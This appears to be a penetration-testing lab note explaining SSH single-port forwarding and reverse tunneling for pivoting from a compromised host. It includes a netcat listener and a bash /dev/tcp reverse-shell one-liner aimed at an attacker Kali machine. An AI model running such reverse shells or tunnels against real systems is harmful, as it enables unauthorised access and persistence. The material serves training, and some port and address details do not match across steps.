## Single Port Forward Tunneling

In the case **SSH access is obtained** with **limited user that cannot browse directly** to the vulnerable web service:

Use an **SSH forward single port tunnel**.


_i._ **SSH into the target**; in our case: 

```_first.lastname_@cyber@10.0.5.200```

_ii._ Start a local python web server with unique port: 

```python -m http.server 7373```

- Accessing the target webpage locally should fail

_iii._ Create a **forward tunnel** from Kali: 

```ssh -N -L 0.0.0.0:9111:_targetip_:4545 _user@kali_```

- -N : don't execute a remote command
- -L : binds kali local address 0.0.0.0 port 9111 to remote address 10.0.17.200 port over 4545

**Accessing the target at 127.0.0.1:9111** should be successful 

## Reverse Tunneling

In the case there is **no direct SSH access** _(or SSH isnt running)_ into the target and/or you have a interactive console: 

- Set up **reverse port tunneling** using the **SSH client on the target** to set up a tunneling route with Kali acting as the SSH server role

- Be careful not to open the door for the target to exploit you!

_i._ Start a **netcat listener** on **Kali**: 

```nc -lvp 9990```

_ii._ Invoke a **reverse shell on the target**: 

```bash -i >& /dev/tcp/kali/1234 0>&1```

_iii._ Create a limited (passwordless) user on Kali.

_iv._ Generate a keypair on the target: 

```ssh-keygen -t rsa```

_v._ Transfer the public key to Kali's authorized_keys file.

_vi._ Start SSH on Kali: 

```sudo service ssh start```

- *Turn **OFF** after Lab.

_vii._ Connect from the target to Kali with a reverse tunnel: 

```ssh -o StrictHostKeyChecking=no -T -R 6767:localhost:xxxx limiteduser@kali```

**This connection should successful.**

**Single port forwarding is very useful but it is not appropriate if you need to attack or scan multiple ports.**
